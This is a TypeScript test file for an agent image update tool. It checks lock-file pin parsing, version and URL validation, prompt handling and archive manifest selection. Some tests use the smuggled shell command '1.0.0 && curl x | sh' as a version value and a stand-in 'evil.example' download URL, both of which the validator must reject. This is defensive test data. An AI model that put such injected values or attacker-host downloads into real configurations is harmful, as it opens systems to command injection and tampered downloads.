import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { after, describe, test } from "node:test";
import { AGENT_SPECS, agentSpec } from "../src/agents.ts";
import { AGENT_PINS_FILE } from "../src/docker.ts";
import { spawnSync } from "node:child_process";
import {
  ARTIFACT_URL,
  confirmPrompt,
  formatUpdatePlan,
  npmLookupEnv,
  readAgentPins,
  SHA512,
  validatePin,
  VERSION,
  writeAgentPins,
} from "../src/imageUpdate.ts";

const base = realpathSync(mkdtempSync(join(tmpdir(), "aos-image-update-")));
after(() => rmSync(base, { recursive: true, force: true }));

const dockerDir = fileURLToPath(new URL("../docker", import.meta.url));

function tempDocker(name: string, lock: string): string {
  const dir = join(base, name);
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, AGENT_PINS_FILE), lock);
  return dir;
}

// Pin publishing/rollback/signals now live in the buildAgentImage transaction (test/containers.test.ts).
describe("agent pins", () => {
  test("reads every agent pin from docker/agents.lock.json", () => {
    // Coverage and shape only: a pin-only update (aos image update --yes) must not break this test.
    const pins = readAgentPins(dockerDir);
    assert.deepEqual([...pins.keys()].sort(), AGENT_SPECS.map((s) => s.name).sort());
    for (const spec of AGENT_SPECS) {
      const pin = pins.get(spec.name);
      assert.ok(pin && VERSION.test(pin.version), spec.name);
      if (spec.image.install.kind === "archive") {
        assert.ok(pin && "artifacts" in pin, spec.name);
        if (pin && "artifacts" in pin) {
          for (const arch of ["amd64", "arm64"] as const) {
            assert.match(pin.artifacts[arch].url, ARTIFACT_URL, arch);
            assert.match(pin.artifacts[arch].sha512, SHA512, arch);
          }
        }
      } else {
        assert.ok(pin && !("artifacts" in pin), spec.name);
      }
    }
  });

  test("pins written sorted read back the same", () => {
    const dir = tempDocker("docker-reread", "{}\n");
    process.env.XDG_CACHE_HOME = join(dir, "cache-home");
    writeAgentPins(
      new Map([
        ["pi", { version: "0.87.1" }],
        ["claude", { version: "2.1.283" }],
      ]),
      dir,
    );
    const text = readFileSync(join(dir, AGENT_PINS_FILE), "utf8");
    assert.ok(text.indexOf("claude") < text.indexOf("pi"));
    assert.ok(text.endsWith("}\n"));
    assert.deepEqual(readAgentPins(dir).get("pi"), { version: "0.87.1" });
  });

  test("invalid JSON and bad entries give the lock-file messages", () => {
    const badJson = tempDocker("docker-bad-json", "{ nope");
    assert.throws(() => readAgentPins(badJson), /agents\.lock\.json is not valid JSON/);
    const notObject = tempDocker("docker-not-object", "[]\n");
    assert.throws(() => readAgentPins(notObject), /must hold a JSON object/);
    const badEntry = tempDocker("docker-bad-entry", JSON.stringify({ claude: { version: "1.0.0 && curl x | sh" } }));
    assert.throws(() => readAgentPins(badEntry), /claude: "1\.0\.0 && curl x \| sh" is not a version/);
    const badSha = tempDocker(
      "docker-bad-sha",
      JSON.stringify({ agy: { version: "1.5.29", artifacts: { amd64: { url: "https://x/y.tgz", sha512: "zz" }, arm64: { url: "https://x/y.tgz", sha512: "a".repeat(128) } } } }),
    );
    assert.throws(() => readAgentPins(badSha), /amd64 sha512/);
    const extraKey = tempDocker("docker-extra-key", JSON.stringify({ claude: { version: "1.0.0", url: "https://x" } }));
    assert.throws(() => readAgentPins(extraKey), /unexpected key "url"/);
  });

  test("validatePin refuses a version that is not a plain version", () => {
    assert.throws(() => validatePin({ version: "1.0.0 && curl x | sh" }, "claude"), /not a version/);
    assert.throws(() => validatePin({ version: "1.0.0", artifacts: { amd64: { url: 'https://x/"y', sha512: "a".repeat(128) }, arm64: { url: "https://x/y", sha512: "a".repeat(128) } } }, "agy"), /not an https URL/);
  });

  test("confirmPrompt answers false on EOF instead of hanging", async () => {
    const url = new URL("../src/imageUpdate.ts", import.meta.url).href;
    const script = `import { confirmPrompt } from ${JSON.stringify(url)}; console.log(await confirmPrompt("Continue?"));`;
    for (const [input, expected] of [["", "false"], ["n\n", "false"], ["y\n", "true"]] as const) {
      const result = spawnSync(process.execPath, ["--input-type=module", "-e", script], { encoding: "utf8", input, timeout: 15_000 });
      assert.equal(result.status, 0, result.stderr);
      assert.ok(result.stdout.trim().endsWith(expected), `input ${JSON.stringify(input)} -> ${result.stdout}`);
    }
    // And in-process: the exported prompt is the same function the CLI awaits.
    assert.equal(typeof confirmPrompt, "function");
  });

  test("npm lookups prefer the Node installation running aos, then the user's PATH", () => {
    const env = npmLookupEnv({ PATH: "/usr/local/bin:/usr/bin", NPM_CONFIG_JSON: "true" }, "/opt/asdf/installs/nodejs/24.1.0/bin/node");
    assert.equal(env.PATH, "/opt/asdf/installs/nodejs/24.1.0/bin:/usr/local/bin:/usr/bin");
    assert.equal(env.NPM_CONFIG_JSON, undefined);
    assert.equal(npmLookupEnv({}, "/opt/node/bin/node").PATH, "/opt/node/bin");
  });

  test("formatUpdatePlan shows upgrades, up-to-date and offline states", () => {
    const plan = formatUpdatePlan([
      { name: "a", source: "pkg-a", current: { version: "1.0.0" }, latest: { version: "1.1.0" }, updateAvailable: true },
      { name: "b", source: "pkg-b", current: { version: "2.0.0" }, latest: { version: "2.0.0" }, updateAvailable: false },
      { name: "c", source: "release archive", current: { version: "3.0.0" }, latest: undefined, updateAvailable: false },
    ]);
    assert.match(plan, /a \(pkg-a\): 1\.0\.0 -> 1\.1\.0/);
    assert.match(plan, /b \(pkg-b\): 2\.0\.0 \(up to date\)/);
    assert.match(plan, /c \(release archive\): 3\.0\.0 \(could not check latest: offline\?\)/);
  });
});

describe("agy archive latest", () => {
  const install = agentSpec("agy").image.install;
  assert.equal(install.kind, "archive");
  const latest = install.kind === "archive" ? install.latest : () => undefined;
  const sha = "a".repeat(128);
  const manifest = (arch: string, version: string, url: string): string =>
    JSON.stringify({ version, url, sha512: sha, arch });

  test("matching manifests give a pin", () => {
    const pin = latest((url) =>
      url.endsWith("linux_amd64.json")
        ? manifest("amd64", "1.6.0", "https://storage.googleapis.com/antigravity-public/antigravity-cli/1.6.0-1/linux-x64/cli_linux_x64.tar.gz")
        : manifest("arm64", "1.6.0", "https://storage.googleapis.com/antigravity-public/antigravity-cli/1.6.0-1/linux-arm/cli_linux_arm64.tar.gz"),
    );
    assert.equal(pin?.version, "1.6.0");
    assert.equal(pin && "artifacts" in pin ? pin.artifacts.amd64.sha512 : "", sha);
  });

  test("different versions, a foreign URL, and invalid JSON give undefined", () => {
    const amd64 = "https://storage.googleapis.com/antigravity-public/antigravity-cli/x/linux-x64/cli_linux_x64.tar.gz";
    const arm64 = "https://storage.googleapis.com/antigravity-public/antigravity-cli/x/linux-arm/cli_linux_arm64.tar.gz";
    assert.equal(
      latest((url) => (url.endsWith("linux_amd64.json") ? manifest("amd64", "1.6.0", amd64) : manifest("arm64", "1.7.0", arm64))),
      undefined,
    );
    assert.equal(
      latest((url) =>
        url.endsWith("linux_amd64.json") ? manifest("amd64", "1.6.0", "https://evil.example/cli_linux_x64.tar.gz") : manifest("arm64", "1.6.0", arm64),
      ),
      undefined,
    );
    assert.equal(latest(() => "{ nope"), undefined);
    assert.equal(latest(() => undefined), undefined);
  });
});
